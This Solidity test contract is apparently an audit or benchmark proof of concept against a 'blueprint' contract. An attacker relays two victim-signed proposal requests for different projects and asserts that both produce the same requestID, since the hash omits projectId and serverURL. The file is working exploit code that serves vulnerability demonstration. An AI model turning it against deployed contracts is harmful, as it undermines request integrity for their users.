// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L04_r2 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function _sign(uint256 pk, bytes32 digest) private returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Two distinct projects, same base64RecParam, same block.
        // proposalRequest's requestID omits projectId and serverURL:
        //   keccak256(block.timestamp, userAddress, base64RecParam, block.chainid)
        bytes32 pidA = keccak256("project-A");
        bytes32 pidB = keccak256("project-B");
        string memory recParam = "recParam";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(PK, blueprint.getRequestProposalDigest(pidA, recParam, url1));
        bytes memory sig2 = _sign(PK, blueprint.getRequestProposalDigest(pidB, recParam, url2));

        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pidA, recParam, url1, sig1);
        assertTrue(req1 != bytes32(0), "first relay failed");

        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pidB, recParam, url2, sig2);

        // Collision: two different projects share the same requestID.
        assertEq(req1, req2, "requestID collision expected");
    }
}
